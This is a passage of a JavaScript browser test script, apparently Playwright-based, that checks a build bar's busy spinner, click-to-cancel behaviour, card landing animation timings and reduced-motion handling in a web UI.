      new MutationObserver((_, o) => { if (document.querySelector(".ag-bar.busy")) { window.__wasBusy = true; o.disconnect(); } })
        .observe(document.body, { subtree: true, childList: true, attributes: true, attributeFilter: ["class"] });
    });
    await q.fill(".ag-in", text);
    await q.press(".ag-in", "Enter");
    await until(q, () => window.__wasBusy, null, { what: "the build to start" });
    await q.waitForSelector(".ag-bar.busy", { state: "detached" });
    await q.waitForSelector(".ag-draft");
  };
  const moving = page.replace("#still=1", "");
  // the spinner runs where motion does (#still=1 stops it); "silent": the mock never answers, so it can't end before this reads it
  const sp = await landPage(moving);
  await sp.fill(".ag-in", "silent build");
  await sp.press(".ag-in", "Enter");
  const spin = await sp.$eval(".ag-bar.busy .ag-go", (e) => { const a = getComputedStyle(e, "::after"); return { name: a.animationName, runs: e.getAnimations({ subtree: true }).some((x) => x.animationName === "spin") }; });
  ok(spin.name.includes("spin") && spin.runs, "the busy button's spinner runs: " + JSON.stringify(spin));
  await sp.close();
  // a mouse click on Build, on an open pill (the bar stays put, the pointer stays on the button): the spinner, until the pointer moves
  const sc = await landPage(moving);
  await sc.evaluate(() => openPill("sel_improve"));
  await sc.fill(".ag-in", "silent build");
  const goBox = await sc.locator(".ag-go").boundingBox(), gx = goBox.x + goBox.width / 2, gy = goBox.y + goBox.height / 2;
  await sc.mouse.move(gx, gy);
  await sc.mouse.down();
  await sc.mouse.up();
  await sc.waitForSelector(".ag-bar.busy");
  // two frames, so the move Chromium makes up after layout has come
  await sc.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))));
  const goNow = () => sc.$eval(".ag-go", (e) => ({ hover: e.matches(":hover"), armed: e.classList.contains("armed"), ink: getComputedStyle(e).color, after: getComputedStyle(e, "::after").content }));
  const clicked = await goNow();
  ok(clicked.hover && !clicked.armed && clicked.ink === "rgba(0, 0, 0, 0)" && clicked.after !== "none", "clicked with the mouse: the spinner shows under the still pointer: " + JSON.stringify(clicked));
  await sc.mouse.move(gx + 3, gy);
  await until(sc, () => getComputedStyle(document.querySelector(".ag-go"), "::after").content === "none", null, { what: "Cancel once the pointer moved" });
  const movedOn = await goNow();
  ok(movedOn.armed && movedOn.ink !== "rgba(0, 0, 0, 0)", "the pointer moves 3 px: the word Cancel: " + JSON.stringify(movedOn));
  await sc.mouse.down();
  await sc.mouse.up();
  await sc.waitForSelector(".ag-bar.busy", { state: "detached" });
  ok((await sc.inputValue(".ag-in")) === "silent build", "and the click cancels, the text back in the bar");
  await sc.close();
  const lq = await landPage(moving);
  await build(lq, "put the selection in notepad");
  let L = await landed(lq);
  ok(L.length === 4 && L.every((x, k) => x[0] === k && x[2]) && L.every((x, k) => !k || x[1] > L[k - 1][1]) && L[0][1] === 0 && L[3][1] <= 1600 && !(await lq.$("#view > .page.fade-in")),
    "a new pill's 4 cards land top-down, rising, each later, into the editor already open on it (no page fade, stagger ≤ 1600 ms): " + JSON.stringify(L));
  ok(L[1][1] - L[0][1] === 200 && L[3][1] - L[2][1] === 200, "4 cards land 200 ms apart: " + JSON.stringify(L));
  const timing = await lq.evaluate(() => {
    const heads = [...document.querySelectorAll(".pill-panel .step-head")], heads4 = window.__an.filter((x) => heads.includes(x.el) && x.frames[0].opacity === 0 && x.frames.at(-1).opacity === 1);
    return { head: [...new Set(heads4.map((x) => x.duration))], fade: [...new Set(window.__an.filter((x) => !heads.includes(x.el) && x.frames.length === 2 && x.frames[0].opacity === 0 && !x.frames[0].transform && x.el.closest(".pill-panel")).map((x) => x.duration))] };
  });
  ok(timing.head.join() === "1040" && timing.fade.join() === "480", "a card lands in 1040 ms, its wires and lane parts fade in 480 ms: " + JSON.stringify(timing));
  await lq.evaluate(() => { window.__an.length = 0; renderPage(pageScroll()); });
  await lq.click(".pill-panel .step-main");
  ok((await landed(lq)).length === 0, "another paint or a pick doesn't land them again");
  await build(lq, "and tell me when it's done");
  L = await landed(lq);
  ok(L.length === 1 && L[0][0] === 4 && L[0][1] === 0 && !(await lq.$("#view > .page.fade-in")), "a follow-up lands only its new card, the page doesn't fade: " + JSON.stringify(L));
  await lq.click(".ag-draft .ag-discard");
  await lq.evaluate(() => openPill("sel_improve"));   // (not the ring's morph: its view transition stalls headless frames here)
  await build(lq, "use Sonnet, drop the paste and notify me");
  L = await landed(lq);
  ok(L.map((x) => x[0]).join() === "0,1", "an edit lands the changed and the new step, not a kept one: " + JSON.stringify(L));
  await lq.close();
  const sq = await landPage(page);
  await build(sq, "put the selection in notepad");
  ok((await sq.evaluate(() => window.__an.length)) === 0, "#still=1: nothing animates");
  await sq.close();
  const cq = await landPage(moving, true);
  await cq.fill(".ag-in", "put the selection in notepad");
  await cq.evaluate(() => { window.__an.length = 0; });
  await cq.press(".ag-in", "Enter");
  const still = await cq.$eval(".ag-bar.busy", (e) => { const w = e.closest(".ag-wrap"), b = getComputedStyle(w, "::before"), go = e.querySelector(".ag-go"), s = getComputedStyle(go), a = getComputedStyle(go, "::after"); return { content: b.content, anim: b.animationName, rim: getComputedStyle(w).boxShadow, ink: s.color, after: a.content, spins: go.getAnimations({ subtree: true }).filter((x) => x.animationName === "spin").length }; });
  ok(still.content === "none" && still.rim.includes("rgba(255, 255, 255, 0.3) 0px 0px 0px 1px inset"), "reduced motion: no travelling glow, a still --line-hi rim while it builds: " + JSON.stringify(still));
  ok(still.ink !== "rgba(0, 0, 0, 0)" && still.after === "none" && still.spins === 0, "reduced motion: the word Cancel shows, no spinner runs: " + JSON.stringify(still));
  await cq.waitForSelector(".ag-draft");
  L = await landed(cq);
  ok(L.length === 4 && L.every((x) => !x[2]) && (await cq.evaluate(() => window.__an.every((x) => x.frames.every((f) => !f.transform)))), "reduced motion: the cards only fade in: " + JSON.stringify(L));
  await cq.close();

  ok(errors.length === 0, "no page errors: " + errors.join(" | "));
  await browser.close();
  console.log(n + " checks passed");
})();
